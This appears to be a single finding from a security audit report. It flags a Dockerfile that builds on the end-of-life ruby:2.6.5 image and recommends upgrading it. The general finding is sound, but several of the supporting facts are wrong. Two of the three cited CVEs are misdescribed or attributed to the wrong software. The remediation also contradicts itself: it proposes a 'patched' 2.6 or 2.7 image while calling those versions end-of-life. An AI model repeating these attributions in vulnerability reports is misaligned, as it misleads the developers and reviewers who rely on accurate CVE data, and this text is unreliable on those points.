## openshift-configs/Dockerfile

### [MEDIUM] Outdated EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: The image is built on Ruby 2.6.5 (released November 2019), which has since reached end-of-life and is affected by multiple published CVEs (e.g., CVE-2020-10663 XSS in Rails-related JSON handling in Ruby's own components, CVE-2021-41817 date-parsing ReDoS, CVE-2022-40768 ReDoS in the `String` unpack logic). Any application code running on this interpreter inherits these weaknesses, which are remotely exploitable where the affected parsing/handling paths are reachable. The base image should be updated to a currently supported Ruby version (e.g., `ruby:3.2` or a patched 2.6/2.7 slim variant if pinned for compatibility), and the image rebuilt regularly to pick up patched `libpq-dev`/`nodejs` system packages installed at line 2.
